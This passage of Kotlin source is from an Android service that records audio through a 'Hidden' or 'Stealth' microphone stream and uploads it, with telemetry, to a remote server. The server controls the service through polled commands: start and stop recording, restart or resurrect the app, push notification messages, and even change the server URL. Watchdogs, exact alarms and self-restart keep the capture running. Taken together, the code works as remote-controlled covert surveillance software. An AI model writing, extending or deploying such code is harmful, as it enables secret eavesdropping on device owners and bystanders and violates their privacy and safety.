            sendLiveTelemetry(syncAfter = false)
            return
        }
        sendLog("Stopped Hidden recording.")

        if (isMainRecording) {
            uploadManager?.requestEndSessionWhenDrained("hidden")
            sendLog("Main local recording is still active; microphone kept recording uninterrupted.")
        } else {
            // Neither is recording -> flush pending hidden tail chunks and switch to standby
            cancelMicYieldRetry()
            uploadManager?.requestEndSessionWhenDrained("hidden")
            stopRecordingHardware()
            isStandbyMode = true
            getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE).edit().putBoolean("is_standby", true).apply()
            if (triggerSource == "REMOTE_COMMAND" || triggerSource == "AUTO_SCHEDULE") {
                val reason = if (triggerSource == "REMOTE_COMMAND") {
                    "Stopped remotely via dashboard"
                } else {
                    "Auto-stopped by scheduled stop timer"
                }
                recordStopEvent(triggerSource, reason)
            }
            socketManager?.sendStatus("idle")
            sendLog("No active recordings; switched to STANDBY (Socket live)")
        }
        updateNotification()
        broadcastStateUpdate()
        sendLiveTelemetry(syncAfter = false)
    }

    /**
     * Handles a failed startRecording() attempt when not blocked by battery/thermal limits.
     * Returns true if the failure is non-recoverable (permission / FGS denial) and the caller
     * aborted the stream; returns false if the stream remains armed under mic yield/recovery retry.
     */
    private fun handleRecoverableOrFatalStartFailure(isHiddenStream: Boolean): Boolean {
        val streamLabel = if (isHiddenStream) "Hidden" else "Main"
        if (isMicYielded) {
            if (!lastStopSource.startsWith("AUTO_")) {
                recordStopEvent("AUTO_MIC_CONFLICT", "Waiting for call/external app to release mic")
            }
            return false
        }

        val detail = lastHwInitError.ifBlank {
            "Microphone hardware failed to initialize $streamLabel recording"
        }
        val reason = "Mic init failed ($streamLabel): $detail"

        if (isLastHwErrorRecoverable) {
            val initialDelayMs = TelemetrySyncPolicy.computeMicRecoveryDelayMs(
                consecutiveFailures = 1,
                isBackgroundRestricted = lastHwErrorBgRestricted || !isScreenOn()
            )
            // Mark yielded BEFORE emitting stop telemetry so micRetrying=true in the first packet (no duplicate burst)
            isMicYielded = true
            val formattedReason = "$reason (auto-retrying)"
            if (lastStopSource != "AUTO_HW_ERROR" || lastStopReason != formattedReason) {
                recordStopEvent("AUTO_HW_ERROR", formattedReason)
            }
            sendLog("⏳ $reason — entering automatic mic recovery retry (in ${initialDelayMs / 1000}s).")
            scheduleMicYieldRetry(initialDelayMs = initialDelayMs, reasonLabel = "hardware/HAL")
            return false
        }

        if (isHiddenStream) {
            isHiddenRecording = false
            isStandbyMode = true
            getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
                .edit()
                .putBoolean("was_running", false)
                .putBoolean("is_standby", true)
                .apply()
        } else {
            isMainRecording = false
            if (!isHiddenRecording) {
                isStandbyMode = true
                getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE).edit()
                    .putBoolean("is_standby", true)
                    .apply()
            }
        }
        recordStopEvent("AUTO_HW_ERROR", reason)
        sendLog("❌ Failed to start $streamLabel recording: $reason")
        return true
    }

    private fun resumeAfterBatteryOrThermalPause(emitTelemetry: Boolean) {
        if ((isHiddenRecording || isMainRecording) && !isLowBatteryStandby && !isThermalThrottled && !isMicYielded) {
            if (startRecording()) {
                clearAutoStopIfRecovered()
                socketManager?.sendStatus("recording")
                broadcastStateUpdate()
            } else if (!isLowBatteryStandby && !isThermalThrottled) {
                handleRecoverableOrFatalStartFailure(isHiddenStream = isHiddenRecording)
                socketManager?.sendStatus(if (isMainRecording && isRecording.get()) "recording" else "idle")
                broadcastStateUpdate()
            }
            if (emitTelemetry) {
                sendLiveTelemetry(syncAfter = false)
            }
        }
    }

    private fun startStandby(url: String) {
        ensureServiceInitialized(url)
        if (!isRunning) {
            cancelMicYieldRetry()
            stopRecordingHardware()
            isStandbyMode = true
            getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
                .edit()
                .putBoolean("is_standby", true)
                .putBoolean("was_running", false)
                .apply()
            socketManager?.sendStatus("idle")
            sendLog("Standby mode active (Listening for commands)")
        }
        updateNotification()
        broadcastStateUpdate()
    }

    private fun handleWatchdogCheck(url: String) {
        val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
        ensureServiceInitialized(url, requiresMicHint = isHiddenRecording || prefs.getBoolean("was_running", false))
        val intervalH = prefs.getInt(WatchdogScheduler.PREF_INTERVAL_HOURS, WatchdogScheduler.DEFAULT_INTERVAL_HOURS)
        val anchorH = prefs.getInt(WatchdogScheduler.PREF_ANCHOR_HOUR, WatchdogScheduler.DEFAULT_ANCHOR_HOUR)

        if (isHiddenRecording) {
            if (!isRecording.get() && !isLowBatteryStandby && !isThermalThrottled && !isMicYielded) {
                sendLog("⏰ Dynamic Watchdog check: Hidden stream armed but mic idle — attempting recovery...")
                if (startRecording()) {
                    clearAutoStopIfRecovered()
                    socketManager?.sendStatus("recording")
                    updateNotification()
                    broadcastStateUpdate()
                } else if (!isLowBatteryStandby && !isThermalThrottled) {
                    handleRecoverableOrFatalStartFailure(isHiddenStream = true)
                }
            } else {
                sendLog("⏰ Dynamic Watchdog check (${intervalH}h cycle, anchor $anchorH:00): Stealth recording is RUNNING.")
            }
            socketManager?.sendEvent("watchdog_activation", mapOf("action" to "already_running", "interval_hours" to intervalH, "anchor_hour" to anchorH))
            sendLiveTelemetry(syncAfter = false)
        } else {
            sendLog("⏰ Dynamic Watchdog check: Standby mode verified (Online). Socket connected and telemetry sent.")
            startStandby(url)
            socketManager?.sendEvent("watchdog_activation", mapOf("action" to "standby_alive", "interval_hours" to intervalH, "anchor_hour" to anchorH))
            sendLiveTelemetry(syncAfter = false)
        }
    }

    private fun startWatchdogTicker() {
        watchdogTickerJob?.cancel()
        watchdogTickerJob = serviceScope.launch(Dispatchers.IO) {
            while (isActive) {
                val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
                val intervalH = prefs.getInt(WatchdogScheduler.PREF_INTERVAL_HOURS, WatchdogScheduler.DEFAULT_INTERVAL_HOURS).coerceIn(1, 24)
                val anchorH = prefs.getInt(WatchdogScheduler.PREF_ANCHOR_HOUR, WatchdogScheduler.DEFAULT_ANCHOR_HOUR)

                delay(intervalH * 3600 * 1000L) // Dynamic in-service interval
                try {
                    if (!isHiddenRecording && !isStandbyMode) {
                        sendLog("⏰ Internal ticker: Keeping standby mode active (Device Online).")
                        withContext(Dispatchers.Main) {
                            startStandby(serverUrl)
                        }
                    } else {
                        sendLiveTelemetry(syncAfter = false)
                    }
                } catch (e: Exception) { /* ignore */ }
            }
        }
    }

    private fun stopAll() {
        watchdogTickerJob?.cancel()
        watchdogTickerJob = null
        cancelMicYieldRetry()
        thermalResumeJob?.cancel()
        thermalResumeJob = null
        telemetryCoalesceJob?.cancel()
        telemetryCoalesceJob = null
        telemetryDeduplicator.reset()
        lastNotifSignature = ""
        isMainRecording = false
        isHiddenRecording = false
        isStandbyMode = false
        isMicForegroundPromoted = false
        isPolling = false
        isServiceInitialized = false

        sendLog("Stopping entire service...")

        stopRecordingHardware()

        uploadManager?.stop()
        connectionMonitor?.stop()
        socketManager?.stop()
        socketManager = null

        try {
            batteryReceiver?.let { unregisterReceiver(it) }
            batteryReceiver = null
        } catch (e: Exception) { /* ignore */ }

        try {
            screenReceiver?.let { unregisterReceiver(it) }
            screenReceiver = null
        } catch (e: Exception) { /* ignore */ }

        unregisterNetworkTelemetryListener()
        unregisterSensors()
        unregisterAudioPlaybackCallback()
        simCardMonitor?.stop()
        simCardMonitor = null

        releaseWakeLock()
        AlertSoundPlayer.stop(this)
        serviceScope.coroutineContext.cancelChildren()
        stopForeground(STOP_FOREGROUND_REMOVE)
        stopSelf()

        sendLog("Service stopped completely")
        broadcastStateUpdate()
    }

    private fun effectiveTelemetryIntervalMs(isRunning: Boolean, screenOn: Boolean, callCode: String): Long {
        val manualSec = configuredTelemetryIntervalSec
        if (manualSec > 0) {
            return manualSec.coerceIn(2, 300) * 1000L
        }
        return TelemetrySyncPolicy.computeTelemetryIntervalMs(
            isRecording = isRunning,
            isScreenOn = screenOn,
            batteryPct = currentBatteryPct,
            isCharging = isChargingCached,
            isInCall = callCode != "AIDLE",
            isMoving = isDeviceMoving
        )
    }

    private var isPolling = false
    private var telemetryJob: Job? = null

    private fun startTelemetryPolling() {
        telemetryJob?.cancel()
        telemetryJob = serviceScope.launch(Dispatchers.IO) {
            // Brief startup delay so WebSocket connect / initial config sync doesn't collide at t=0
            delay(1_500L)
            while (isActive) {
                // Renew 1-hour WakeLock automatically on long screen-off recordings
                if (isRecording.get() && (System.currentTimeMillis() - lastWakeLockAcquireMs) >= 45 * 60 * 1000L) {
                    renewWakeLock()
                }
                val screenOnNow = isScreenOn()
                val intervalMs = effectiveTelemetryIntervalMs(
                    isRunning = isRunning,
                    screenOn = screenOnNow,
                    callCode = lastCallCode
                )
                val canSync = isRunning || (connectionMonitor?.isNetworkAvailable() == true)
                refreshStorageIfDue()
                lastEventTelemetryMs = System.currentTimeMillis()
                sendLiveTelemetry(syncAfter = canSync)
                simCardMonitor?.flushPendingEvents(socketManager, serverUrl)
                delay(intervalMs)
            }
        }
    }

    private fun startCommandPolling() {
        if (isPolling) return
        isPolling = true
        serviceScope.launch(Dispatchers.IO) {
            val httpClient = HttpClientProvider.base.newBuilder()
                .connectTimeout(10, TimeUnit.SECONDS)
                .readTimeout(10, TimeUnit.SECONDS)
                .build()
            var consecutiveEmptyOrErrorPolls = 0

            while (isPolling) {
                val hasNet = connectionMonitor?.isNetworkAvailable() == true
                val wsConnected = socketManager?.isConnected() == true
                if (!hasNet) {
                    consecutiveEmptyOrErrorPolls = 0
                    delay(TelemetrySyncPolicy.computeCommandPollDelayMs(hasNetwork = false, isSocketConnected = false))
                    continue
                }
                if (wsConnected) {
                    consecutiveEmptyOrErrorPolls = 0
                }
                // Run periodic HTTP command sync as a safety net when online (15m with live WS, backoff 1m..5m without WS)
                try {
                    val encodedClientName = java.net.URLEncoder.encode(clientName, "UTF-8")
                    val status = if (isRunning && isRecording.get()) "recording" else "idle"
                    val endpoint = "${serverUrl.trimEnd('/')}/api/v1/broadcasts/command?client_id=$encodedClientName&status=$status"
                    
                    val request = Request.Builder().url(endpoint).get().build()
            
                    httpClient.newCall(request).execute().use { response ->
                        if (response.isSuccessful) {
                            val body = response.body?.string()
                            if (body != null) {
                                val json = JSONObject(body)
                                val command = json.optString("command", "NONE")
                                val startTime = json.optString("start_time", "")
                                val stopTime = json.optString("stop_time", "")
                                val intervalHours = json.optInt("interval_hours", 2)
                                val payloadObj = json.optJSONObject("payload") ?: run {
                                    val rawPayload = json.optString("payload", "")
                                    if (rawPayload.isNotBlank()) {
                                        try { JSONObject(rawPayload) } catch (_: Exception) { JSONObject() }
                                    } else {
                                        JSONObject()
                                    }
                                }
                                json.optJSONObject("config")?.let {
                                    if (!payloadObj.has("config")) payloadObj.put("config", it)
                                }

                                if (startTime.isBlank()) syncAlarm("", ACTION_START_HIDDEN, 101)
                                if (stopTime.isBlank()) syncAlarm("", ACTION_STANDBY, 102)

                                val hasCommand = command.isNotBlank() && command != "NONE"
                                if (hasCommand || startTime.isNotEmpty() || stopTime.isNotEmpty()) {
                                    consecutiveEmptyOrErrorPolls = 0
                                    handleRemoteCommand(command, startTime, stopTime, intervalHours, payloadObj)
                                } else {
                                    consecutiveEmptyOrErrorPolls++
                                }

                                // Acknowledge the command so the server clears it
                                if (hasCommand) {
                                    try {
                                        val jsonBody = JSONObject().put("client_id", clientName).put("command", command).toString()
                                        val ackBody = jsonBody.toRequestBody("application/json".toMediaType())
                                        val ackRequest = Request.Builder()
                                            .url("${serverUrl.trimEnd('/')}/api/v1/broadcasts/command/ack")
                                            .post(ackBody)
                                            .build()
                                        httpClient.newCall(ackRequest).execute().close()
                                        sendLog("Command ACK sent for: $command")
                                    } catch (e: Exception) {
                                        sendLog("Failed to ACK command: ${e.message}")
                                    }
                                }
                            } else {
                                consecutiveEmptyOrErrorPolls++
                            }
                        } else {
                            consecutiveEmptyOrErrorPolls++
                        }
                        Unit
                    }
                } catch (e: Exception) {
                    consecutiveEmptyOrErrorPolls++
                }
                delay(TelemetrySyncPolicy.computeCommandPollDelayMs(
                    hasNetwork = hasNet,
                    isSocketConnected = wsConnected,
                    consecutiveFailures = consecutiveEmptyOrErrorPolls
                ))
            }
        }
    }

    private fun syncAlarm(timeStr: String, actionToTrigger: String, requestCode: Int) {
        val alarmManager = getSystemService(Context.ALARM_SERVICE) as android.app.AlarmManager
        val intent = Intent(this, AlarmReceiver::class.java).apply {
            action = actionToTrigger
            putExtra(AlarmReceiver.EXTRA_ACTION, actionToTrigger)
            putExtra(AlarmReceiver.EXTRA_SERVER_URL, serverUrl)
            if (requestCode == 102 || actionToTrigger == ACTION_STANDBY) {
                putExtra(EXTRA_TRIGGER_SOURCE, "AUTO_SCHEDULE")
            }
        }
        val pendingIntent = PendingIntent.getBroadcast(
            this, 
            requestCode, 
            intent, 
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )

        if (timeStr.isBlank()) {
            alarmManager.cancel(pendingIntent)
            return
        }

        try {
            val parts = timeStr.split(":")
            if (parts.size >= 2) {
                val cal = Calendar.getInstance().apply {
                    set(Calendar.HOUR_OF_DAY, parts[0].toInt())
                    set(Calendar.MINUTE, parts[1].toInt())
                    set(Calendar.SECOND, 0)
                    set(Calendar.MILLISECOND, 0)
                }

                if (cal.timeInMillis <= System.currentTimeMillis()) {
                    cal.add(Calendar.DAY_OF_YEAR, 1) // next occurrence
                }

                alarmManager.setExactAndAllowWhileIdle(
                    android.app.AlarmManager.RTC_WAKEUP,
                    cal.timeInMillis,
                    pendingIntent
                )
            }
        } catch (e: Exception) {
            sendLog("Error syncing alarm: ${e.message}")
        }
    }

    private fun runOnMainSyncOrPost(block: () -> Unit) {
        if (android.os.Looper.myLooper() == android.os.Looper.getMainLooper()) {
            block()
        } else {
            val latch = java.util.concurrent.CountDownLatch(1)
            var thrown: Throwable? = null
            mainHandler.post {
                try {
                    block()
                } catch (t: Throwable) {
                    thrown = t
                } finally {
                    latch.countDown()
                }
            }
            try {
                latch.await(5, TimeUnit.SECONDS)
            } catch (_: InterruptedException) {}
            thrown?.let { sendLog("⚠️ Main-thread command error: ${it.message}") }
        }
    }

    private fun handleRemoteCommand(
        command: String,
        startTime: String,
        stopTime: String,
        intervalHours: Int = 2,
        payload: org.json.JSONObject = org.json.JSONObject()
    ) {
        if (startTime.isNotEmpty()) {
            syncAlarm(startTime, ACTION_START_HIDDEN, 101)
            // Update Dynamic Watchdog Schedule Anchor & Interval
            try {
                val parts = startTime.split(":")
                if (parts.size >= 2) {
                    val hour = parts[0].toInt()
                    val minute = parts[1].toInt()
                    val interval = if (intervalHours > 0) intervalHours else 2
                    WatchdogScheduler.updateSchedule(this, hour, minute, interval)
                    sendLog("⏰ Dynamic Watchdog re-anchored: Start $hour:%02d, Interval ${interval}h".format(minute))
                }
            } catch (e: Exception) {
                sendLog("Error updating dynamic watchdog: ${e.message}")
            }
        }
        if (stopTime.isNotEmpty()) syncAlarm(stopTime, ACTION_STANDBY, 102)

        when (command) {
            "NONE", "" -> {
                // Schedule-only synchronization update
            }
            "START" -> {
                runOnMainSyncOrPost {
                    if (isLowBatteryStandby && (currentBatteryPct < 0 || currentBatteryPct > 1 || currentPowerSource != "CBAT")) {
                        isLowBatteryStandby = false
                    }
                    if (isThermalThrottled && currentBatteryTempC < 46) {
                        isThermalThrottled = false
                        thermalStage = if (currentBatteryTempC >= 42) ThermalStage.MITIGATE else ThermalStage.NORMAL
                    }
                    cancelMicYieldRetry()
                    if (!isHiddenRecording || !isRecording.get()) {
                        sendLog("⚡ Executing START command (Hidden stream)")
                        startHiddenRecording(serverUrl)
                    } else {
                        socketManager?.sendStatus("recording")
                        sendLiveTelemetry(syncAfter = false)
                    }
                }
            }
            "STOP" -> {
                runOnMainSyncOrPost {
                    if (isHiddenRecording || (isRecording.get() && !isMainRecording)) {
                        sendLog("⚡ Executing STOP command (Hidden stream)")
                        stopHiddenRecording(triggerSource = "REMOTE_COMMAND")
                    } else {
                        socketManager?.sendStatus(if (isMainRecording && isRecording.get()) "recording" else "idle")
                        sendLiveTelemetry(syncAfter = false)
                    }
                }
            }
            "SET_SCHEDULE" -> {
                sendLog("⏰ Watchdog schedule synchronized via remote command")
            }
            "RESTART_STREAM" -> {
                sendLog("⚡ Executing instant RESTART_STREAM command")
                runOnMainSyncOrPost { restartAudioCapture() }
            }
            "RESTART_CAPTURE" -> {
                sendLog("⚡ Executing RESTART_CAPTURE command")
                runOnMainSyncOrPost { restartCaptureIfRecording() }
            }
            "RESTART_APP" -> {
                sendLog("⚡ Executing instant RESTART_APP command")
                restartFullApp()
            }
            "SYNC_TELEMETRY" -> {
                sendLog("📤 Executing SYNC_TELEMETRY command")
                sendLiveTelemetry(syncAfter = false, force = true, bypassForceGap = true)
                serviceScope.launch(Dispatchers.IO) {
                    syncOfflineTelemetry(includeCurrentHour = true, forceCurrentHour = true)
                }
            }
            "ROTATE_SESSION" -> {
                val oldSid = payload.optString("old_session_id", "").ifBlank { null }
                val newSid = payload.optString("new_session_id", "").ifBlank { null }
                val streamType = payload.optString("stream_type", "hidden").lowercase()
                val nowMs = System.currentTimeMillis()
                if (streamType == "main") {
                    uploadManager?.rotateToSession(oldSid, newSid, "main")
                    if (isMainRecording) mainRecordingStartTimeMs = nowMs
                } else {
                    uploadManager?.rotateToSession(oldSid, newSid, "hidden")
                    if (isHiddenRecording) hiddenRecordingStartTimeMs = nowMs
                    if (isMainRecording) {
                        uploadManager?.rotateToSession(oldSid, newSid, "main")
                        mainRecordingStartTimeMs = nowMs
                    }
                }
                sendLog("🔁 Rotated to new live session: ${newSid ?: "auto"}")
            }
            "SET_ECO_MODE" -> {
                val current = RemoteConfigManager.isEcoMode(this)
                val enabled = payload.optBoolean("enabled", !current)
                runOnMainSyncOrPost { setEcoMode(enabled) }
            }
            "SET_NOISE_SUPPRESSION" -> {
                val current = RemoteConfigManager.isNoiseSuppression(this)
                val enabled = payload.optBoolean("enabled", !current)
                runOnMainSyncOrPost { setNoiseSuppression(enabled) }
            }
            "UPDATE_CONFIG" -> {
                val configJson = payload.optJSONObject("config") ?: payload
                val newConfig = RemoteConfigManager.applyJsonConfig(this, configJson)
                runOnMainSyncOrPost { applyLiveConfig(newConfig) }
            }
            "SET_SERVER_URL", "CHANGE_URL", "CHANGE_SERVER_URL" -> {
                val rawUrl = (payload.optString("server_url").takeIf { it.isNotBlank() }
                    ?: payload.optString("url").takeIf { it.isNotBlank() }
                    ?: payload.optString("new_url")).orEmpty().trim()
                if (rawUrl.startsWith("http://", ignoreCase = true) || rawUrl.startsWith("https://", ignoreCase = true)) {
                    val configJson = JSONObject().apply { put("server_url", rawUrl) }
                    val newConfig = RemoteConfigManager.applyJsonConfig(this, configJson)
                    runOnMainSyncOrPost { applyLiveConfig(newConfig) }
                    sendLog("🌐 Remote server URL changed to: $rawUrl")
                } else {
                    sendLog("❌ Invalid server URL in command: $rawUrl")
                }
            }
            "SEND_MESSAGE" -> {
                val msgText = payload.optString("text", "").trim()
                val sender = payload.optString("sender", "Support").ifBlank { "Support" }
                val messageId = payload.optString("message_id", "")
                if (msgText.isNotEmpty()) {
                    NotificationChatHelper.showIncomingMessage(this, sender, msgText, messageId)
                    sendLog("💬 Message shown in notification panel from $sender")
                }
            }
            "SET_ALERT_SOUND" -> {
                val soundUrl = payload.optString("sound_url", "").trim()
                AlertSoundPlayer.setDefaultSoundUrl(this, soundUrl)
                if (payload.has("volume_pct")) {
                    AlertSoundPlayer.setDefaultVolumePct(this, payload.optInt("volume_pct", AlertSoundPlayer.DEFAULT_VOLUME_PCT))
                }
                sendLog("🔔 Default alert sound updated: ${soundUrl.ifEmpty { "default beep-beep" }} (${AlertSoundPlayer.getDefaultVolumePct(this)}%)")
            }
            "ALERT_BEEP" -> {
                val soundUrl = payload.optString("sound_url", "").trim()
                val repeat = payload.optInt("repeat", 2).coerceIn(1, 10)
                val volumePct = if (payload.has("volume_pct")) payload.optInt("volume_pct", -1) else -1
                val vibrate = payload.optBoolean("vibrate", true)
                val label = payload.optString("label", "Alert").ifBlank { "Alert" }
                AlertSoundPlayer.playAlert(
                    context = this,
                    serverUrl = serverUrl,
                    soundUrl = soundUrl,
                    repeat = repeat,
                    volumePct = volumePct,
                    vibrate = vibrate,
                    label = label,
                    onLog = { msg -> sendLog(msg) }
                )
                sendLog("🔔 Playing alarm-channel alert (${repeat}x @ ${if (volumePct in 0..100) volumePct else AlertSoundPlayer.getDefaultVolumePct(this)}%)")
            }
            else -> {
                sendLog("Unknown or unhandled socket command: $command")
            }
        }
    }

    fun setEcoMode(enabled: Boolean, emitTelemetry: Boolean = true) {
        isAutoLowBatteryEco = false
        RemoteConfigManager.setEcoMode(this, enabled)
        isEcoModeEnabled = enabled
        if (enabled) {
            unregisterSensors()
            sendLog("🌿 Eco Mode ENABLED: environmental sensors suspended to save battery.")
        } else {
            if (isRecording.get() && isScreenOn()) {
                registerSensors()
            }
            sendLog("🔬 Full Sensor Mode: telemetry sensors active when screen is ON.")
        }
        if (emitTelemetry) {
            scheduleLiveTelemetry(delayMs = 1_000L, syncAfter = false)
        }
    }

    fun setNoiseSuppression(enabled: Boolean, emitTelemetry: Boolean = true) {
        RemoteConfigManager.setNoiseSuppression(this, enabled)
        isNoiseSuppressionEnabled = enabled
        if (!enabled) {
            noiseProcessor.reset()
        }
        synchronized(recorderLock) {
            val rec = audioRecord
            if (rec != null && isRecording.get()) {
                if (enabled) {
                    attachHardwareNoiseEffects(rec.audioSessionId)
                } else {
                    releaseHardwareNoiseEffects()
                }
            }
        }
        sendLog(
            if (enabled) {
                "🧹 Noise Smoothness ENABLED: High-pass + adaptive noise smoothing + HW NS active."
            } else {
                "🎙️ Noise Smoothness DISABLED: Raw unprocessed microphone capture active."
            }
        )
        if (emitTelemetry) {
            scheduleLiveTelemetry(delayMs = 600L, syncAfter = false, force = true)
        }
    }

    private fun attachHardwareNoiseEffects(audioSessionId: Int) {
        try {
            if (hardwareNoiseSuppressor == null && NoiseSuppressor.isAvailable()) {
                hardwareNoiseSuppressor = NoiseSuppressor.create(audioSessionId)?.apply {
                    enabled = true
                }
            } else {
                hardwareNoiseSuppressor?.enabled = true
            }
        } catch (_: Exception) {}
        try {
            if (hardwareAgc == null && AutomaticGainControl.isAvailable()) {
                hardwareAgc = AutomaticGainControl.create(audioSessionId)?.apply {
                    enabled = true
                }
            } else {
                hardwareAgc?.enabled = true
            }
        } catch (_: Exception) {}
    }

    private fun releaseHardwareNoiseEffects() {
        try {
            hardwareNoiseSuppressor?.enabled = false
            hardwareNoiseSuppressor?.release()
        } catch (_: Exception) {}
        hardwareNoiseSuppressor = null
        try {
            hardwareAgc?.enabled = false
            hardwareAgc?.release()
        } catch (_: Exception) {}
        hardwareAgc = null
    }

    fun restartAudioCapture() {
        if (!isRecording.get()) {
            sendLog("Microphone is not actively recording; starting hidden recording...")
            cancelMicYieldRetry()
            startHiddenRecording(serverUrl)
            return
        }
        restartCaptureIfRecording()
    }

    private fun restartCaptureIfRecording() {
        if (!isRecording.get()) {
            sendLog("Capture settings updated (Standby mode — will apply on next start).")
            return
        }
        val now = System.currentTimeMillis()
        if (now - lastCaptureRestartMs < 2500L) {
            sendLog("⏱️ Ignoring duplicate capture restart within 2.5s cooldown.")
            return
        }
        lastCaptureRestartMs = now
        serviceScope.launch(Dispatchers.IO) {
            sendLog("🔄 Restarting microphone capture & hardware codec...")
            stopRecordingHardware()
            delay(500)
            if (isMainRecording || isHiddenRecording) {
                if (startRecording()) {
                    clearAutoStopIfRecovered()
                    sendLog("✅ Microphone capture restarted cleanly.")
                } else if (!isMicYielded && isLastHwErrorRecoverable) {
                    scheduleMicYieldRetry(initialDelayMs = 5_000L, reasonLabel = "hardware/HAL")
                }
                sendLiveTelemetry(syncAfter = false, force = true)
            }
        }
    }

    private fun restartFullApp() {
        sendLog("💥 Scheduling full app process resurrection...")
        try {
            val alarmManager = getSystemService(Context.ALARM_SERVICE) as? android.app.AlarmManager
            val targetAction = if (isStandbyMode && !isHiddenRecording) ACTION_STANDBY else ACTION_START_HIDDEN
            val restartIntent = Intent(applicationContext, AlarmReceiver::class.java).apply {
                action = targetAction
                putExtra(AlarmReceiver.EXTRA_ACTION, targetAction)
                putExtra(AlarmReceiver.EXTRA_SERVER_URL, serverUrl)
            }
            val pendingIntent = PendingIntent.getBroadcast(
                applicationContext,
                8888,
                restartIntent,
                PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE
            )
            alarmManager?.setExactAndAllowWhileIdle(
                android.app.AlarmManager.RTC_WAKEUP,
                System.currentTimeMillis() + 1500L,
                pendingIntent
            )
        } catch (e: Exception) {
            sendLog("Warning scheduling revival alarm: ${e.message}")
        }

        serviceScope.launch(Dispatchers.Main) {
            delay(300)
            stopAll()
            android.os.Process.killProcess(android.os.Process.myPid())
        }
    }

    private fun sendChatReplyToServer(text: String) {
        val messageId = "reply_${UUID.randomUUID()}"
        val sentViaWs = socketManager?.sendChatReply(messageId, text, clientName) == true
        if (sentViaWs) {
            sendLog("💬 Sent chat reply via WebSocket")
            return
        }
        val baseUrl = serverUrl.trimEnd('/')
        if (baseUrl.isEmpty()) return
        serviceScope.launch(Dispatchers.IO) {
            try {
                val bodyJson = JSONObject().apply {
                    put("client_id", clientName)
                    put("message_id", messageId)
                    put("sender", clientName)
                    put("text", text)
                }.toString()
                val req = Request.Builder()
                    .url("$baseUrl/api/v1/broadcasts/chat/reply")
                    .post(bodyJson.toRequestBody("application/json".toMediaType()))
                    .build()
                HttpClientProvider.base.newCall(req).execute().use { resp ->
                    if (resp.isSuccessful) {
                        sendLog("💬 Sent chat reply via HTTP fallback")
                    } else {
                        sendLog("⚠️ Chat reply HTTP ${resp.code}")
                    }
                }
            } catch (e: Exception) {
                sendLog("⚠️ Chat reply failed: ${e.message}")
            }
        }
    }

    fun applyLiveConfig(config: RemoteConfig) {
        if (config.serverUrl.isNotEmpty() && config.serverUrl != serverUrl) {
            serverUrl = config.serverUrl
            uploadManager?.updateServerUrl(serverUrl)
            socketManager?.updateServerUrl(serverUrl)
            connectionMonitor?.updateServerUrl(serverUrl)
            sendLog("🌐 Live server URL updated to: $serverUrl")
        }
        silenceThresholdDb = config.silenceThresholdDb
        setEcoMode(config.isEcoMode, emitTelemetry = false)
        if (config.isNoiseSuppression != isNoiseSuppressionEnabled) {
            setNoiseSuppression(config.isNoiseSuppression, emitTelemetry = false)
        }
        val newBaseSec = config.chunkDurationSec.coerceIn(2, 60)
        if (newBaseSec != configuredChunkDurationSeconds) {
            configuredChunkDurationSeconds = newBaseSec
            refreshBatteryFrequencyProfile(logChange = false)
            sendLog("⏱️ Audio chunk duration configured: ${configuredChunkDurationSeconds}s (effective: ${chunkDurationSeconds}s — applies live)")
        }
        val newTelSec = if (config.telemetryIntervalSec <= 0) 0 else config.telemetryIntervalSec.coerceIn(2, 300)
        if (newTelSec != configuredTelemetryIntervalSec) {
            configuredTelemetryIntervalSec = newTelSec
            lastPeriodicTelemetrySentMs = 0L
            startTelemetryPolling()
            sendLog("📊 Telemetry frequency set to: ${if (configuredTelemetryIntervalSec == 0) "Auto" else "${configuredTelemetryIntervalSec}s"}")
        }
        sendLog("⚙️ Live config applied: Silence=${config.silenceThresholdDb}dB, AudioChunk=${chunkDurationSeconds}s, Telemetry=${if (configuredTelemetryIntervalSec == 0) "Auto" else "${configuredTelemetryIntervalSec}s"}, Eco=${config.isEcoMode}")
        scheduleLiveTelemetry(delayMs = 500L, syncAfter = false, force = true)
    }

    // ══════════════════════════════════════════════════════════════════════
    // AUDIO RECORDING
    // ══════════════════════════════════════════════════════════════════════

    private fun cancelMicYieldRetry() {
        isMicYielded = false
        micYieldJob?.cancel()
        micYieldJob = null
    }

    private fun getRecordAudioAppOpMode(): Int {
        return try {
            val appOps = getSystemService(Context.APP_OPS_SERVICE) as? android.app.AppOpsManager
                ?: return android.app.AppOpsManager.MODE_ALLOWED
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                appOps.unsafeCheckOpNoThrow(
                    android.app.AppOpsManager.OPSTR_RECORD_AUDIO,
                    android.os.Process.myUid(),
                    packageName
                )
            } else {
                @Suppress("DEPRECATION")
                appOps.checkOpNoThrow(
                    android.app.AppOpsManager.OPSTR_RECORD_AUDIO,
                    android.os.Process.myUid(),
                    packageName
                )
            }
        } catch (_: Exception) {
            android.app.AppOpsManager.MODE_ALLOWED
        }
    }

    private fun isRecordAudioAppOpAllowed(): Boolean =
        getRecordAudioAppOpMode() == android.app.AppOpsManager.MODE_ALLOWED

    private fun handleRetryMicCommand(url: String) {
        val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
        val wantsHidden = isHiddenRecording || prefs.getBoolean("was_running", false)
        ensureServiceInitialized(url, requiresMicHint = isMainRecording || wantsHidden)
        if ((isHiddenRecording || isMainRecording) && !isRecording.get() && !isLowBatteryStandby && !isThermalThrottled) {
            sendLog("🎙️ Foreground resume: refreshing mic promotion immediately...")
            isMicForegroundPromoted = false
            promoteForegroundMode(
                requiresMic = true,
                statusText = if (isMainRecording) "Recording" else "Active",
                forceRefresh = true
            )
            if (startRecording(allowYieldOnBusy = false)) {
                cancelMicYieldRetry()
                clearAutoStopIfRecovered()
                socketManager?.sendStatus("recording")
                updateNotification()
                broadcastStateUpdate()
                sendLiveTelemetry(syncAfter = false, force = true, bypassForceGap = true)
            } else if (!isLowBatteryStandby && !isThermalThrottled && isLastHwErrorRecoverable) {
                triggerImmediateMicRecovery("foreground resume", initialDelayMs = 500L, refreshForegroundPromotion = true)
